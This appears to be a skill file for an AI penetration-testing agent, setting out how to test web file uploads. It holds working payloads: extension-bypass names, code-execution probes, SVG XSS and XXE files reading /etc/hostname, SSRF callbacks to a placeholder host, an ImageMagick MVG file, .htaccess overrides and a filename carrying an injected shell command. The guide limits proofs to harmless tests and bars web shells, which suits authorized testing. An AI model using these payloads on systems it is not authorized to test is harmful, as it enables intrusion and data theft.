---
name: file-upload
description: "File upload vulnerability testing. Use when a target accepts file uploads (bypasses, webshells, content-type tricks)."
metadata:
  user-invocable: "true"
---

# File Upload

## Start here

Use when the app takes a file: avatar, attachment, import, theme or plugin, document to convert, "upload from a URL".

First know the normal way
1. Upload a good small file. Where does it come back: which address, which domain, under your name or a new one? curl -si that
   address and note Content-Type, Content-Disposition and nosniff. Most of what is possible follows from these.
2. Is it re-made? Download it and compare (sha256sum): a changed file was re-encoded, things hidden in it may be gone.

Then change one thing at a time, so that you learn which one is checked
3. The name (x.php), the part's Content-Type (image/png), the first bytes (GIF89a). Refused with .php but fine with .q7x:
   a list of forbidden names, try its gaps: .phtml .phar .php5 .pHp   x.php.jpg   x.jpg.php   x.php.   x.php%20   x.php::$DATA
4. Does it RUN? A file that only calculates: <?php echo 48211*7; ?> . Open its address: 337477 = it runs.
   The source comes back, or a download: it doesn't. JSP <%= 48211*7 %>   ASPX <%@ Page %><%= 48211*7 %>
5. Does a browser run it? .html, .svg, .xml on the app's own domain: then it is stored xss. svg:
   <svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>     In osm: prove_xss.
6. The name as an attack: ../q7x.txt (directory-traversal)   "><img src=x onerror=alert(1)>.png (xss)
   a;sleep 5;.png (command-injection)   a'.png (sql-injection). The same name as a file of your second account: replaced?
7. What reads it afterwards? Archive: zip-slip. svg, docx, xlsx: xxe, ssrf. csv: csv-injection. Picture, video or PDF converter:
   a callback from it (ssrf), then its version (cve-exploits). Upload from a URL: ssrf.
8. Who may fetch it? Open the address as another account and without a login (idor). Signed links: presigned-urls.

Proof
- 337477 from the address of your file; for a browser, the script ran and alert(document.domain) shows the app's domain.
- No web shell, no reverse shell. Delete your files after, or say in the report where they are.

Do not report
- "It took my .php": accepted is not executed. Without a run or a reader it is nothing.
- A script in an svg that is only shown with <img>: there it never runs. Only opened by its own address.
- Content-Disposition: attachment, or a separate domain for uploads: that is the protection (say so, if you chain it).
- No virus scan, big files accepted, a wrong Content-Type alone.

## Reference

### Names

```
PHP      .php .phtml .phar .pht .php3 .php4 .php5 .php7 .phps (shows the source) .inc
ASP.NET  .aspx .ashx .asmx .asp .asa .cer .cshtml .config
Java     .jsp .jspx .jspf .jsw .jsv .war
Others   .cfm .cfml .cfc (ColdFusion)   .pl .py .rb .cgi   .shtml (server-side-include-injection)
```

Which of them run depends on the server's settings; .php.jpg runs only on an Apache with a loose AddHandler.

```
x.php%00.jpg                     PHP before 5.3.4
x.php.   x.php%20   x.php::$DATA   x.php:.jpg      Windows cuts the end off
x.php/   x.php%0a   x.php;.jpg (old IIS)
filename="ok.jpg"; filename="x.php"                two names: check and storage may read different ones
Content-Type missing, or sent twice
a very long name: the ending .jpg is cut off at the limit
```

### Content

```
GIF89a;<?php echo 48211*7; ?>                                 first bytes of a GIF
exiftool -Comment='<?php echo 48211*7; ?>' x.jpg              in the metadata of a real picture, then name it x.php
```

Code in a picture runs only if the name makes the server run it, or through file-inclusion:
`?page=../uploads/x.jpg`, or a zip that holds x.php: `?page=zip://uploads/a.zip%23x.php`

### Settings files (lab only: they change the folder for everybody)

```
.htaccess    AddType application/x-httpd-php .q7x            Apache with AllowOverride on
.user.ini    auto_prepend_file=x.gif                         PHP as FPM or CGI; needs a .php file in that folder
web.config   handler for another ending                      IIS
```

### SVG

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200"><image href="http://YOURS/svg" width="200" height="200"/></svg>
<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY t SYSTEM "file:///etc/hostname">]><svg xmlns="http://www.w3.org/2000/svg"><text y="20">&t;</text></svg>
```

The first is ssrf, the second xxe; both only if the server draws the picture.

### Converters

```
push graphic-context
viewbox 0 0 640 480
fill 'url(http://YOURS/mvg)'
pop graphic-context
```

- That is a .mvg (also named .png or .svg) for an old or loosely set ImageMagick. Others: CVE-2016-3714 (ImageTragick),
  CVE-2022-44268 (a PNG that reads a file), ExifTool CVE-2021-22204 (DjVu data, before 12.24), Ghostscript CVE-2024-29510 (before 10.03.1).
  [gifoeb](https://github.com/neex/gifoeb) shows leaked memory of an old ImageMagick in the preview of a GIF.
- ffmpeg: a playlist (#EXTM3U) named .avi or .mp4 can make it fetch addresses or read files.
- Office and PDF: pictures and templates from outside, and HTML turned to PDF: headless-browser.
- Apache Struts CVE-2024-53677: a path in the upload's parameters.

### Between upload and check

The file may be at its address for a moment before it is checked and deleted. Ask for the address in a loop while you upload
(race-condition). Also look for chunked uploads: is the whole file checked, or only the first piece?

### Storage in the cloud

- Your browser uploads straight to the bucket: change the key and the Content-Type in the signed request. Refused = signed.
- text/html in a bucket under the app's own domain (a CDN) is xss there; on the storage's domain it is mostly nothing.

### Fix to name in the report

- A new random name and an ending from a list, stored outside the web folder; pictures re-encoded; served from another domain with
  Content-Disposition: attachment and nosniff; converters in a sandbox without network.

### Tools and references

- [fuxploider](https://github.com/almandin/fuxploider), Burp's Upload Scanner (https://portswigger.net/bappstore), exiftool.
- Files valid in two formats: http://goo.gl/pquXC2 and https://github.com/abzcoding/Notes/blob/master/pentest/corkami.com
- https://portswigger.net/web-security/file-upload

## Also: PDF viewer, Ghostscript
- A site with its own PDF.js before 4.2.67 (see pdf.worker) runs script from a crafted font in a PDF, on its origin: CVE-2024-4367.
- Does Ghostscript open it? A PostScript text named .jpg: %!PS /Helvetica findfont 40 scalefont setfont 50 400 moveto product show ( ) show revision 20 string cvs show showpage      The preview
  then shows the program and its version.
